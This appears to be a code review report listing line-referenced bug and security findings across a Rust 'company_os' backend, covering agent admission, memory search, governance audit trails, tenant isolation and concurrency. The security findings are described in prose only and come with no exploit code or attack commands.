### `src/company_os/agent_hooks.rs`

- [418](src/company_os/agent_hooks.rs:418) **security**: The separate-verifier approval for a high-stakes call is matched only on task and the client-chosen call_id, never on tool_name, input_digest or effect. An approval granted for one benign input therefore admits any other high-stakes tool/input the agent later submits under the same call_id. Also, nothing in src/ creat…
- [617](src/company_os/agent_hooks.rs:617) **logic-error**: A receipt is accepted only if its admission is under 60s old, so any tool that runs longer than about a minute cannot record its terminal receipt. It is instead logged as an error-severity `agent_tool_unadmitted_result_refused`. The unexplained +30 also contradicts the 30s `expires_at` advertised in the admission resp…

### `src/company_os/agent_runs.rs`

- [209](src/company_os/agent_runs.rs:209) **logic-error**: The orphan reconciler targets every running zeron-desktop row, but grants are issued only when execution_mode is worker|unattended (run_requires_desktop_capability). An attended or pending-mode desktop run never gets a grant, so the reconciler always cancels it grace_seconds (30 min in http_ops) after start as 'deskto…
- [402](src/company_os/agent_runs.rs:402) **dead-code**: This is a #[cfg(test)]-only function whose doc comment describes production admission ('Canonicalize caller-declared model identity into server-derived provenance'). Production never calls it, and its ledger_adopted/host_named/host_default vocabulary appears nowhere else in src; real admission goes through HostModelBi…
- [934](src/company_os/agent_runs.rs:934) **logic-error**: The binding-required allowlist has the underscore spelling only, but the canonical external_system everywhere else (reconcilers, run_requires_desktop_capability, tests, binding_matches_run) is 'zeron-desktop'. A zeron-desktop run in a non-worker mode (e.g. the default 'pending') is therefore admitted without the host_…
- [1315](src/company_os/agent_runs.rs:1315) **security**: On an idempotent retry the code mints a fresh signed desktop capability grant for the existing run to whichever principal is retrying, and never checks that this principal admitted the run. Any SCOPE_TASKS principal in the company who knows another principal's external_run_id can get a live grant bound to that run.
- [2722](src/company_os/agent_runs.rs:2722) **security**: The audit actor for the task_created governance event is taken from the caller-supplied body.owner_persona (or 'company_os'), while the authenticated actor returned by revalidate_mutation_admission_tx at line 2624 is thrown away. Any SCOPE_TASKS caller can therefore attribute the promotion to an arbitrary principal in…
- [3029](src/company_os/agent_runs.rs:3029) **misleading**: This test and the malformed-identity test at line 3060 only exercise the test-only resolve_admitted_model_affinity, not post_agent_run or HostModelBinding. They look like coverage of admission-time model provenance but cannot catch a regression in the code that actually runs.

### `src/company_os/agent_runtime.rs`

- [149](src/company_os/agent_runtime.rs:149) **misleading**: The module docs say this 'mirrors the precedence in client.rs' and that 'the dashboard never contradicts the runtime'. In fact LlmClient::slots_from_env defaults to openai, openrouter, sglang, vllm, xai, gemini, anthropic, ollama, while this function gives openrouter, openai, ..., anthropic, xai, gemini, so primary_pr…

### `src/company_os/agent_transport_adapter.rs`

- [22](src/company_os/agent_transport_adapter.rs:22) **misleading**: The module contract says 408 and 5xx become transient `ProviderRejected`, but lines 1148-1154 classify them as `Ambiguous`; only 429 is transient ProviderRejected. A ReconcileOnly capability therefore surfaces ReconciliationRequired for these statuses where the header promises a retry.
- [695](src/company_os/agent_transport_adapter.rs:695) **security**: The OpenRouter branch and both from_company_gateway branches call credential_boundary.validate_provider, but the Ollama branch of from_env returns without it. Under an enforced boundary that admits only the OpenRouter gateway, this is a bypass; from_env has no production caller (only the test at 1825), so it is also d…
- [1011](src/company_os/agent_transport_adapter.rs:1011) **logic-error**: When a 200 response is rejected after parsing (model-identity mismatch, malformed tool call, or empty content), the handler releases the capacity lease and returns without calling charge_active_provider_response_budget, although `usage` and `cost` have already been received. Tokens the provider billed are never charge…

### `src/company_os/agents.rs`

- [335](src/company_os/agents.rs:335) **misleading**: The claim is false for this module: list_agents (AgentListItem flattens CompanyAgentRow), org_chart, get_agent_inventory (line 504), the create/patch responses and llm-context's agent_run_profile all serialize adapter_config verbatim. If adapter_config can hold secrets, these GET responses leak them.
- [785](src/company_os/agents.rs:785) **logic-error** *(plausible)*: create_agent inserts a caller-supplied role such as 'admin' directly. Migration 20260806180000's trigger rejects privileged-role INSERTs unless the caller is the table owner, and no definer create routine exists (patch_agent uses company_agent_role_set), so under the non-owner runtime role this likely fails and surfac…
- [1049](src/company_os/agents.rs:1049) **logic-error**: `title`, `capabilities`, `briefing` and `adapter_type` are plain `#[serde(default)] Option<Value>`, so serde maps JSON `null` to `None` (keep current) and the `Some(Value::Null)` arms in opt_str_patch and at line 1264 can never run. Clients cannot clear these fields; only `reports_to` and `budget_monthly_cents` use pr…

### `src/company_os/background_jobs.rs`

- [572](src/company_os/background_jobs.rs:572) **logic-error**: If any single orphan fails here (run in settlement_pending, run/task mismatch, or the serde decode at line 608), the `?` aborts the whole batch and rolls back every settlement already made in it. Rows come back in the same ORDER BY run_id,id each time, so that one row blocks every later orphan for the company, and the…

### `src/company_os/bead_correlation.rs`

- [423](src/company_os/bead_correlation.rs:423) **logic-error**: The reconciler picks up every finished run whatever its status, but company_runtime_stamp_bead_completion refuses anything outside success/error/cancelled (for example a public-API 'waiting' run with finished_at set). Refused rows are never stamped, so they come back every sweep ahead of newer rows in the oldest-first…

### `src/company_os/blob_artifacts.rs`

- [117](src/company_os/blob_artifacts.rs:117) **security**: The object (up to 16 MiB) is written to S3 before lock_mutation_authority_tx and revalidate_mutation_admission_tx run. A request whose principal fails revalidation, or whose index/receipt transaction fails, still leaves an orphaned object in the tenant's bucket with no index row or governance receipt.

### `src/company_os/board.rs`

- [308](src/company_os/board.rs:308) **misleading**: The code does not put unmatched tasks in backlog: the filter `t.state == col.state` just drops them. fetch_tasks only excludes cancelled/closed, so every `close_pending` task (a valid state per tasks_state_chk) is counted in total_tasks but shows up in no column.

### `src/company_os/bundle.rs`

- [386](src/company_os/bundle.rs:386) **logic-error**: The existence check runs outside the transaction and the suffixed slug is never re-checked. Importing the same bundle twice (or a race) fails with a unique violation even though slug_suffix_if_exists was requested.
- [552](src/company_os/bundle.rs:552) **swallowed-error**: Agent-scoped memories whose agent was not imported, and agent+broadcast memories (line 568), are skipped with `continue`, and nothing in the returned governance value reports it. An import can silently lose memory entries.
- [619](src/company_os/bundle.rs:619) **swallowed-error**: A sqlx error from compute_goal_ancestry_tx is swallowed inside the import transaction. Postgres has already aborted the transaction, so the next query fails with a generic 'current transaction is aborted' that hides the real cause.

### `src/company_os/business_data.rs`

- [225](src/company_os/business_data.rs:225) **logic-error**: `source["id"]` is a serde_json `Value::String`, so `.to_string()` produces the JSON literal with its quote characters (for example `"\"3f2c...\""`), and that value is stored as governance_events.subject_id. The receipt can never be joined or looked up by the real UUID text.
- [302](src/company_os/business_data.rs:302) **logic-error**: When a sync run arrives without source_id, `upsert_source_tx` runs ON CONFLICT (company_id, source_kind, name) DO UPDATE with `sync_mode='connector'`, status healthy/error, and `config_summary={created_from:sync_run}`. That silently overwrites an operator-configured source's sync_mode and config_summary on every such …
- [342](src/company_os/business_data.rs:342) **logic-error**: When `source_id` is supplied, a successful sync never clears an earlier 'error' status, so the source stays 'error' forever. The no-source_id path does reset it to 'healthy' through the upsert, so the two paths disagree.
- [356](src/company_os/business_data.rs:356) **copy-paste**: This repeats the Value::to_string bug: the sync-run receipt's subject_id is stored with embedded JSON quotes rather than as the bare UUID.
- [496](src/company_os/business_data.rs:496) **copy-paste**: This repeats the Value::to_string bug: the definition receipt subject_id includes literal quote characters, so it will not match the definition id.
- [694](src/company_os/business_data.rs:694) **stub-or-fake**: The 'next_30d_revenue' forecast is all-time order revenue (`load_order_revenue` has no date window) multiplied by a hardcoded 8% 'growth placeholder', persisted with a fixed confidence of 0.66. The result is a fabricated number stored as a forecast signal.
- [883](src/company_os/business_data.rs:883) **copy-paste**: This repeats the Value::to_string bug: the analytics-store receipt subject_id is the quoted JSON string, not the UUID.
- [1294](src/company_os/business_data.rs:1294) **logic-error**: When no mirror row exists, the per-source external_id is used as the company-wide canonical key. Two different sources that both use id '1' for different customers (CRM vs ERP) collapse into one canonical customer, and the second source's mirror binds to the wrong entity.

### `src/company_os/canonical_promotion.rs`

- [256](src/company_os/canonical_promotion.rs:256) **concurrency**: Stale-lock stealing is check-then-remove. Two cross-process waiters can both see the old lock as stale, one creates a fresh lock, and the other then deletes that fresh lock, so both proceed into the git index at once.
- [703](src/company_os/canonical_promotion.rs:703) **concurrency**: write_and_commit_decision is fully synchronous: it spawns git subprocesses, takes a std::sync::Mutex, and busy-waits on a file lock with thread::sleep for up to 30s. It is called directly from the async handler here (and from try_compound_to_git at line 1379) with no spawn_blocking, so it stalls a tokio worker thread.
- [752](src/company_os/canonical_promotion.rs:752) **swallowed-error**: If the claim was superseded after the git commit succeeded, the handler returns 409 with no failure record or receipt. The committed canonical document then exists in git with no DB stamp or governance event pointing at it.
- [1366](src/company_os/canonical_promotion.rs:1366) **security**: try_compound_to_git commits the self-improvement rationale to git without `redact_secret_text`. The HTTP promotion path redacts via `canonical_memory_content`, and a test enforces 'redacted before becoming a git document', but this path does not, so a secret in an LLM-produced rule lands in git history.

### `src/company_os/capability_integrity.rs`

- [67](src/company_os/capability_integrity.rs:67) **logic-error**: A required ref with an unrecognized or typo'd kind (such as 'skills' or 'tools') is silently dropped instead of refused, so the claim gate never checks it despite the module's 'must not proceed' contract.

### `src/company_os/ccir_registry.rs`

- [237](src/company_os/ccir_registry.rs:237) **security**: The GET lists a tenant's halt conditions with no principal check and no verify_company, needing only the shared transport bearer, while arm and ingest are governed and tested as refusing ungoverned callers.

### `src/company_os/claim_preparation.rs`

- [166](src/company_os/claim_preparation.rs:166) **logic-error**: required_skills ignores the `role` field and matches kind case-sensitively. A skill ref marked optional/advisory/related still refuses the claim with required_skill_unavailable, and a ref with no kind is treated as a skill by capability_integrity but never required of the agent, so the two gates disagree.

### `src/company_os/code_mode_driver.rs`

- [539](src/company_os/code_mode_driver.rs:539) **concurrency**: The yield deadline cancels an in-flight HTTP long poll, but the executor's next() keeps waiting up to the fixed wait_ms=5000 and consumes the host line anyway, so a tool_call/done that arrives after the client dropped is written to a closed socket and lost. If `wait` re-polls while the orphaned handler is still pendin…
- [1030](src/company_os/code_mode_driver.rs:1030) **swallowed-error**: fail_host discards a failed or unconfirmed termination and still clears the live cell. The wait(terminate) path treats exactly this condition as 'termination could not be confirmed' and keeps the cell live, so here a still-running sandboxed cell can be orphaned with no error or evidence.
- [1059](src/company_os/code_mode_driver.rs:1059) **misleading**: The exec tool advertises a max_output_tokens pragma, and parse_exec_source parses it into ParsedExecSource.max_output_tokens, but the driver never reads it. with_status always truncates with the fixed OUTPUT_TOKEN_BUDGET, so the model-facing contract is silently ignored.

### `src/company_os/code_mode_transport.rs`

- [143](src/company_os/code_mode_transport.rs:143) **concurrency**: The client has no request or connect timeout, and send_line and terminate are awaited with no deadline in the driver (only recv_line runs under timeout_at). A stalled executor therefore hangs exec, nested tool-result delivery, wait(terminate) and fail_host indefinitely.

### `src/company_os/coding_primitives.rs`

- [51](src/company_os/coding_primitives.rs:51) **misleading**: Of the console pages these routes point to, only issues (and approvals) read a query param. trace?focus, files?focus&tab=evidence, playbooks?skill, agents?customer and review?conflict are never read (no searchParams.get for them in web/company-console), so 5 of 8 schemes open a generic page that ignores the id, while …
- [101](src/company_os/coding_primitives.rs:101) **stub-or-fake**: Beyond start/status/stop, nothing in the repo runs an LSP diagnostics/hover/references/definition request; the only consumer of the schema is a console contract test. The lsp_bridge_request tool returns success 'LSP diagnostics request prepared' with this descriptor, even though the agentchatUtility text promises cita…
- [113](src/company_os/coding_primitives.rs:113) **stub-or-fake**: The DAP actions launch/attach/set_breakpoint/stack_trace/evaluate etc. have no implementation anywhere. dap_bridge_request reports success 'DAP stack_trace request prepared' with only this static descriptor, while agentchatUtility tells the agent to use it to inspect live state.
- [143](src/company_os/coding_primitives.rs:143) **stub-or-fake**: This only echoes its inputs into a JSON descriptor: no checkpoint, rewind, retain or recall ever happens, and `action` is not validated against allowedActions. The memory_checkpoint_action tool still reports 'memory rewind action prepared' as a success.

### `src/company_os/coding_worker_runtime.rs`

- [690](src/company_os/coding_worker_runtime.rs:690) **misleading**: This doc says vendor-tier writes are confined to the clone. The profile built below grants the clone file-read* only; scratch_root is the only writable tree, and the Containment docs and tests at 4056/4131 say the same. The public function's doc describes the security boundary backwards.
- [1674](src/company_os/coding_worker_runtime.rs:1674) **security**: Any existing directory at the derived clone path is reused without ledger, digest, owner, or symlink checks. is_dir follows symlinks, and bridge_root binds governed writes to this path, so a symlinked or stale clone would receive them. Only a fresh clone goes through the digest-verified vault path, which contradicts t…
- [2167](src/company_os/coding_worker_runtime.rs:2167) **magic-constant**: The 10s cancellation drain budget equals the two sequential internal cleanup deadlines (5s Darwin EPERM retry at 958 plus 5s reap timeout at 3305) with no headroom. It also does not cover the unbounded child.wait at 3316, the stderr join, or the evidence DB writes, so on the slow path the future can be dropped before …
- [3323](src/company_os/coding_worker_runtime.rs:3323) **concurrency**: The stderr drain task is awaited with no timeout after only the worker's process group was killed. The sandbox allows process-fork and does not stop setsid/setpgid, so a descendant that leaves the group and keeps stderr open blocks this await (and the run) forever, past the TTL deadline. The JoinError is also silently…

### `src/company_os/colgrep_bridge.rs`

- [80](src/company_os/colgrep_bridge.rs:80) **concurrency**: The `--version` availability probe is a blocking process spawn plus wait with no timeout. workspace_search_status() calls it (and colgrep_on_path) directly from the async handler get_workspace_colgrep_status without spawn_blocking, as does the error path in post_workspace_colgrep. A slow or hung `zg`/`colgrep` binary …

### `src/company_os/compaction_guidelines.rs`

- [145](src/company_os/compaction_guidelines.rs:145) **logic-error**: The comment claims the replay bounds evidence identically to the real inventory, but inventory_markers_with_rules makes one marker per matching trimmed LINE. The replay instead uses the first 120 chars of the whole span. For a multi-line span, or one where the keyword sits past char 120, the replay tests a different s…
- [237](src/company_os/compaction_guidelines.rs:237) **security**: The doc says this redaction keeps transcript secrets out of the governance row, but redact_text is the gentle prefix-only redactor meant for operand fields. Its sibling redact_secret_text (entropy-aware) is the one documented for governance and proposal payloads, so JWTs and unprefixed random keys in spans, failing_st…
- [333](src/company_os/compaction_guidelines.rs:333) **logic-error**: This constant is passed as apply_proposal_tx's `approved_by` argument, so self_improvement_applies.approved_by records "compaction_guideline" as the approving principal. The audit trail names a surface string, not a verifier.
- [415](src/company_os/compaction_guidelines.rs:415) **misleading**: The comment says this applies row lets the effectiveness sweep score and auto-roll back the guideline, but compaction proposals have no failure_event_id. The sweep's failure_class is therefore '' and post_count is always 0, so the score is always 1.0 whenever needed_spans is non-empty. rollback_eligible is also false …
- [490](src/company_os/compaction_guidelines.rs:490) **logic-error**: Only the proposal that owns the guideline row is marked rolled_back. A duplicate proposal that converged on the same active rule (apply_proposal_tx's ON CONFLICT path) stays 'applied' with an apply row that points at a now-inactive guideline, so its failure class is never re-opened.

### `src/company_os/company_memory.rs`

- [1077](src/company_os/company_memory.rs:1077) **logic-error**: create_memory derives summary_l0/l1 from title+body when none are supplied, but a PATCH that changes title or body without summaries keeps the old derived summaries. fetch_shared_memory_addon, fetch_agent_memory_addon and the markdown export prefer summary_l1 over body, and the default l0_l1 search surface ignores bod…
- [1446](src/company_os/company_memory.rs:1446) **security**: Any mutation-authorized principal (no human attestation) can post a 'supersedes' edge that sets is_latest=false on any entry, including verified memory, because the immutability trigger exempts is_latest. That hides reviewed knowledge from latest-only retrieval and shared-context injection without going through review.
- [1726](src/company_os/company_memory.rs:1726) **logic-error**: Unlike fetch_shared_memory_addon, which filters is_latest = true and the valid_from/valid_to window (and has a test saying superseded or expired rows 'must not be injected'), the agent-memory addon has no such filters. Superseded and expired agent memories are injected into task LLM context.

### `src/company_os/company_memory_hybrid.rs`

- [988](src/company_os/company_memory_hybrid.rs:988) **concurrency**: A process-wide tokio Mutex is held from here through the fingerprint query, the full corpus load (up to 50k rows) and the spawn_blocking FTS5 index build, and is only released at line 1054. Every tenant's lexical search is serialized behind one tenant's DB round-trips and index rebuild. The dense cache has the same pa…
- [1791](src/company_os/company_memory_hybrid.rs:1791) **logic-error**: The PPR graph is built from the first HSM_MEMORY_PPR_NODE_LIMIT (default 2000) entries by UUID order, regardless of the seeds. personalized_pagerank silently ignores seeds that are not in the node set, so in a tenant with more than 2000 memories the graph channel mostly runs on an arbitrary subgraph without its seeds.
- [2024](src/company_os/company_memory_hybrid.rs:2024) **security**: Community summaries persist raw title, summary and body excerpts without `redact_secret_text` (the BM25 path redacts the same fields). They go into an append-only table whose trigger forbids deleting the newest version, so an excerpt outlives erasure or redaction of the source memory.
- [2173](src/company_os/company_memory_hybrid.rs:2173) **security**: The external reranker's ids are never checked against the candidate set, so any UUID it returns becomes a search result (line 2771 `fused = re`). The caller `fetch_memory_rows_ordered` in company_memory.rs hydrates by id with no company or scope filter, so a misbehaving or shared reranker can inject out-of-scope or cr…
- [2454](src/company_os/company_memory_hybrid.rs:2454) **dead-code**: w_fts and w_vec (HSM_MEMORY_RRF_WEIGHT_FTS/_VEC) are only pushed into `weights`, and nothing ever reads that Vec. Fusion uses min_max_fusion_scored with HSM_MEMORY_FUSION_WEIGHT_* and hardcoded 1.0/0.8 weights, so these two env knobs do nothing.
- [2764](src/company_os/company_memory_hybrid.rs:2764) **logic-error**: Texts are fetched only for the first 80 ids (`slice`), but the reranker gets the full `fused` list and its answer then replaces `fused` wholesale. Every candidate past 80, and any id the reranker leaves out, is silently dropped from the results, even though the default limit is 200.

### `src/company_os/company_navigator/context.rs`

- [911](src/company_os/company_navigator/context.rs:911) **logic-error**: externals_of leaves out the client's `source_external_ids` (mirror-source ids), even though client_json lists them as aliases and clients_by_external matches them in the reverse direction. Orders, tickets and invoices whose customer_external_id is a mirror-source id resolve to the client, but never show up in the clie…

### `src/company_os/company_navigator/lifecycle.rs`

- [120](src/company_os/company_navigator/lifecycle.rs:120) **logic-error**: The planned payload is stored through `redact_value`, which applies the high-entropy secret heuristic, and `execute_action_tx` later rebuilds the task's title, spec, capability_refs, evidence_refs and dedupe_keys from that stored copy. High-entropy mixed-case identifiers (Outlook message ids in evidence_refs, crypto a…
- [243](src/company_os/company_navigator/lifecycle.rs:243) **misleading**: For a verification_failed action this tells the caller to re-run execute. `execute_action_tx` returns early and idempotently once an executed receipt exists (line 1375), so re-running execute changes nothing, and an agent following this next_action will loop without repairing anything.
- [1131](src/company_os/company_navigator/lifecycle.rs:1131) **logic-error**: `action_digest` leaves out owner_persona, priority and due_at. Re-planning the same intent, bindings and evidence with a corrected due date, priority or owner therefore returns the original plan and silently drops the new values, with no idempotent or conflict flag. The task is then executed with the stale values.

### `src/company_os/company_ralph.rs`

- [123](src/company_os/company_ralph.rs:123) **logic-error**: The reviewer always gets the daemon's process cwd as its workspace. The worker it is checking runs in `isolated_workspace_root` when a branch workspace exists (http_worker.rs:7187), so file claims are checked against the wrong checkout. ReviewContext has no field to carry the worker's workspace.
- [256](src/company_os/company_ralph.rs:256) **logic-error**: The scan walks lines from the end, so a wrapped continuation line of REVISE feedback that begins with "blocked" (for example "blocked tasks remain...") matches before the real REVISE line is reached. The result is a terminal Blocked verdict instead of Revise; a trailing line starting with "revise" has the same effect …

### `src/company_os/company_resilience/attractor.rs`

- [481](src/company_os/company_resilience/attractor.rs:481) **swallowed-error**: Any single company's error (a definition that fails to parse, which is mapped to Protocol at line 375, or any SQL error) aborts the whole batch. Companies are ordered by id, so one bad company stops measurement for every company after it on every tick, and the caller logs only a generic warning without the company id.

### `src/company_os/company_resilience/commands.rs`

- [296](src/company_os/company_resilience/commands.rs:296) **swallowed-error**: The episode SQL function signals client errors through SQLSTATE: 40001 for a version conflict, 23514 for an invalid transition or kind, and 23505 when an idempotency key is reused. db_err turns all of them into a 500 'Internal database error', so callers cannot tell a stale expectedVersion or illegal transition from a…
- [410](src/company_os/company_resilience/commands.rs:410) **logic-error**: Manual crossings only require boundarySemantics to be an object, yet records.rs computes distance from `operator` ('<=' or else '>='), and thresholds::append_observation errors (Protocol) when a prior event in the same owner/key/version lacks a '>='/'<=' operator. The repo's own test records {"comparator":"lte"}, whic…

### `src/company_os/company_resilience/detector.rs`

- [390](src/company_os/company_resilience/detector.rs:390) **concurrency**: The transaction is REPEATABLE READ, and the earlier `SELECT company_set_tenant_context` has already fixed the snapshot before this lock is taken. A second reconciler waiting on the lock therefore resumes with a stale snapshot and hits serialization failures on the state row's FOR UPDATE and ON CONFLICT instead of bein…
- [444](src/company_os/company_resilience/detector.rs:444) **logic-error**: One company's error, such as a serialization failure or an episode-function exception, aborts the loop for every later company in id order. Because the list is a fixed `ORDER BY company_id LIMIT` with no cursor, a persistently failing company starves all companies after it on every tick.

### `src/company_os/company_resilience/durable.rs`

- [69](src/company_os/company_resilience/durable.rs:69) **logic-error**: explicit_state() decides 'collapsed' and 'recovering' only from the 100 most recently updated episodes. Once detector-opened overshoot episodes accumulate, an older confirmed collapse episode drops out of the window and the report stops showing the company as collapsed.

### `src/company_os/company_resilience/producers.rs`

- [72](src/company_os/company_resilience/producers.rs:72) **logic-error**: The automation tick passes 1000, so the threshold reconciler only ever processes the first 1000 company ids and never uses a cursor; companies beyond that never get crossing history. The `?` at line 78 also lets one company's error, for example an unparseable prior boundary semantics, stop reconciliation for every lat…

### `src/company_os/company_resilience/producers/output_lineage.rs`

- [448](src/company_os/company_resilience/producers/output_lineage.rs:448) **logic-error**: Lineage is deduplicated by output_ref alone: here, through the UNIQUE(company_id,output_kind,output_ref) constraint, and through the NOT EXISTS filter at lines 413-422. Any later frame or run that emits the same string ref (for example a reused path) is therefore never attributed, even though the idempotency key at li…
- [502](src/company_os/company_resilience/producers/output_lineage.rs:502) **logic-error**: This has the same fixed first-N company window as the threshold reconciler, with no cursor, so companies past the limit never receive output lineage. The `?` at line 508 aborts the whole pass on the first failing company.

### `src/company_os/company_resilience/records.rs`

- [72](src/company_os/company_resilience/records.rs:72) **logic-error**: provider_health is derived from the single most recent complete snapshot, but the broker producer (producers.rs:267) writes one-provider snapshots per run. A later 'ready' report from provider B therefore replaces an earlier 'quota_exhausted' from provider A, and resilience_state goes back to healthy although A is sti…

### `src/company_os/company_search.rs`

- [59](src/company_os/company_search.rs:59) **misleading**: The doc comment says this depth is "deliberately larger than MAX_LIMIT", but MAX_LIMIT is 100. A single-kind search with limit=100 can never return more than 50 rows.
- [166](src/company_os/company_search.rs:166) **logic-error**: Migration 20260411100000 dropped idx_company_memory_fts and recreated it with `|| coalesce(entity_type,'') || coalesce(entity_id,'')` appended, so this 4-column expression no longer matches any index. Memory search is a sequential scan, which is exactly what the doc comment on SearchKind says this constant exists to p…
- [451](src/company_os/company_search.rs:451) **logic-error**: Each kind is capped at 50 candidates, so a kind with 500 matches still contributes 50. With one kind requested and limit >= 50, `truncated` is false while matches remain unseen, which is the "capped list looks like the whole answer" failure the comment says this flag prevents.

### `src/company_os/company_search/supplemental.rs`

- [45](src/company_os/company_search/supplemental.rs:45) **logic-error**: Supplemental kinds return fixed scores (1.0/0.8/0.5). merge_ranked normalises each kind to its best hit (so all-0.5 kinds become 1.0) and then breaks ties on raw score, where 0.5 beats typical ts_rank_cd values of about 0.1. As a result, every substring hit from activity, comments, documents and connectors sorts above…

### `src/company_os/company_skills.rs`

- [550](src/company_os/company_skills.rs:550) **logic-error**: The "immutable content" hash serializes the whole contract, including lifecycle-mutable fields (enabled, trust_state, reload_generation) and the `signature` field itself. A signer has to sign a digest that covers its own signature slot and the trust flags, and re-PUTting an identical body with a different `enabled` va…
- [811](src/company_os/company_skills.rs:811) **security**: put_company_skill stores the client-supplied `trust_state` (Trusted is allowed by validate()), `enabled` and `signature` without running verify_skill_signature. A PUT can create a row that is already `trusted`, and the `enable` lifecycle action then passes because it checks only the stored trust_state, skipping the si…

### `src/company_os/company_skills/selector.rs`

- [260](src/company_os/company_skills/selector.rs:260) **logic-error**: validate_slug allows uppercase and the DB uniqueness on (company_id, slug) is case-sensitive, so two promoted skills differing only in case are legal rows. They make every recommend call fail with InvalidInput, which is mapped to 400 and blamed on the caller.

### `src/company_os/config_contract.rs`

- [215](src/company_os/config_contract.rs:215) **misleading**: hsm_console.rs:101-104 loads the files in reverse with dotenvy so that an ambient export beats every file, and says that is "exactly the precedence config_contract::resolve reports". Here, though, any file definition wins the attribution. When a stale shell export shadows the files, the report names a file that did no…

### `src/company_os/connectors.rs`

- [1738](src/company_os/connectors.rs:1738) **security**: The persisted trigger subscription's created_by is taken from the request body even though the governed actor was just resolved (line 1637). Callers can therefore attribute subscriptions to arbitrary identities in the listed row.

### `src/company_os/context_map_peek.rs`

- [149](src/company_os/context_map_peek.rs:149) **logic-error**: The summary's "notes" count is computed as the section count minus 3, which bears no relation to the number of observations. For example, paths+tools+notes without a task_id reports 0 notes. This wrong value is persisted as distill_summary and in the context_map_proposed governance event.

### `src/company_os/context_map_promotion.rs`

- [78](src/company_os/context_map_promotion.rs:78) **security**: The verifier recorded as governance-event actor (line 297), memory provenance written_by, and proposal verifier comes from the client-supplied body (default "operator"). The verified admission.actor and the actor returned by revalidate_mutation_admission_tx are ignored, so any admitted caller can attribute a high-seve…

### `src/company_os/context_policy.rs`

- [301](src/company_os/context_policy.rs:301) **security**: GET /api/company/context-policies/:id fetches by global id with no company predicate and no admission check. Any caller of the read API can read another tenant's policy by UUID.
- [782](src/company_os/context_policy.rs:782) **logic-error**: Discarded chunks are only scored 0, not excluded, so they are kept whenever keep_top_k >= chunk count or other chunks also score 0 (a tie resolved by index). That contradicts the module contract (line 15) and the migration comment that discard_tags are never included; the rationale can then report kept=true with a dis…

### `src/company_os/context_repo.rs`

- [180](src/company_os/context_repo.rs:180) **security**: All filesystem mutations (directory creation, manifest and INDEX writes) happen before admission.require_company and revalidate_mutation_admission_tx (lines 221-234). A principal revoked or de-scoped after the central guard still gets its side effects on disk before the request is refused.
- [235](src/company_os/context_repo.rs:235) **swallowed-error**: The ensure_layout governance event is the only write in this transaction, and its failure is discarded. The aborted transaction's COMMIT then silently rolls back and the handler returns ok:true with no audit record for the filesystem changes it just made.
- [401](src/company_os/context_repo.rs:401) **concurrency**: The previous publish is read from the pool before the transaction and before lock_mutation_authority_tx, and it is never re-read under the lock. Two concurrent publishes for the same session both supersede the same predecessor and both leave an is_latest=true snapshot; context_repo_snapshot has no entity key to dedupe…
- [495](src/company_os/context_repo.rs:495) **misleading**: The publish, ensure (line 237), and rollback (line 640) governance events all hardcode actor 'context_repo'. The authenticated actor and governance returned by revalidate_mutation_admission_tx are discarded, so the audit trail cannot say who published or rolled back shared memory.
- [555](src/company_os/context_repo.rs:555) **logic-error**: Rollback does not check that the target is the newest non-rolled-back publish for its session. Rolling back P2 while P3 (previous=P2) is live marks P1's memory is_latest=true while P3's memory is also still latest. The row is also read outside the transaction and the final UPDATE does not re-check rolled_back_at IS NU…

### `src/company_os/cow_shell_adapter.rs`

- [256](src/company_os/cow_shell_adapter.rs:256) **misleading**: This arm handles `child.output()` returning an `Err` (a process spawn/I-O failure, e.g. the sandboxed shell could not even be launched), not a non-zero exit status, yet it is tagged `CowShellRefusalCode::NonZeroExit`. A caller branching on the refusal code will misclassify an infrastructure failure as 'the command ran…

### `src/company_os/dead_star.rs`

- [609](src/company_os/dead_star.rs:609) **logic-error**: accrue_royalty inserts a dead_star_royalty_events row bound to contrib_id without first checking that the contributor exists, unlike the sibling review_with_contributor and patch_contributor handlers which explicitly fetch and 404 on a missing contributor. A mistyped or deleted contrib_id instead trips the FK constrai…

### `src/company_os/desktop_control.rs`

- [654](src/company_os/desktop_control.rs:654) **logic-error**: persist_observation_tx accepts any observation whose client-supplied captured_at is up to FRAME_TTL_SECONDS (60s) old, but expiry is computed from that same captured_at plus the same 60s window, so an observation near the staleness boundary is persisted already expired (or expires within seconds). The very next comput…

### `src/company_os/desktop_control/local_adapter.rs`

- [189](src/company_os/desktop_control/local_adapter.rs:189) **magic-constant**: This adapter-local staleness window (30s) is stricter than FRAME_TTL_SECONDS (60s) used by desktop_control.rs to accept and expire the same observation. A frame that the HTTP layer still treats as live (age up to 60s) will be rejected as "stale or future-dated" when select_observation()/execute() or bound_observation(…

### `src/company_os/dialogue_migration.rs`

- [88](src/company_os/dialogue_migration.rs:88) **copy-paste**: Every legacy Message with role Tool is mapped to a ToolResult event using the same fixed literal call_id, so a session with two or more Tool-role messages produces colliding call_ids in the migrated store. The parallel loop over `message.tool_results` two lines below correctly synthesizes a unique id per index (`legac…

### `src/company_os/executable_plan_runtime.rs`

- [467](src/company_os/executable_plan_runtime.rs:467) **swallowed-error**: In `execute_executable_plan` (and identically at line 507 in `resume_executable_plan`), `result` from the real plan execution is computed first, but the function then does `lock.rollback().await?; result` — if the advisory-lock transaction's rollback itself errors (e.g. the pool connection drops), that rollback error …

### `src/company_os/execution_controller.rs`

- [1415](src/company_os/execution_controller.rs:1415) **dead-code**: Repo-wide grep finds zero callers of this ~145-line function anywhere (not the router, not `post_controlled_execute` — which returns HTTP 410 GONE for `claude_harness`/`ax_harness` instead of calling it — and not a single test). Unlike the rest of the file's 'legacy' harness code, which the module doc says is kept for…

### `src/company_os/executor_bridge.rs`

- [123](src/company_os/executor_bridge.rs:123) **concurrency**: This process-wide tokio Mutex guard is held across the subsequent connect_http_resolved(...).await (lines 139-147), which carries a 30s startup_timeout; every other concurrent caller of executor_mcp_connection (tool calls, status probe, connector sync, for every company) blocks behind one cold/slow handshake instead o…

### `src/company_os/extension_platform.rs`

- [284](src/company_os/extension_platform.rs:284) **security**: The credential-redaction allowlist only matches exact spellings such as secret_value/secretvalue and private_key/privatekey plus a 'credential' substring; a manifest field literally named secret, apikey, api_key, or clientSecret is not caught and passes through safe_manifest() unredacted into the desktop-facing inspec…
- [391](src/company_os/extension_platform.rs:391) **logic-error**: For a caret constraint like ^0.2.3, semver specifies that major version 0 only allows patch-level compatibility, but this matches any candidate whose major segment is 0, so a 0.9.9 dependency wrongly satisfies ^0.2.3. The same function also gates the 'enable' lifecycle transition in extension_registry.rs (dependency_v…

### `src/company_os/extension_transport.rs`

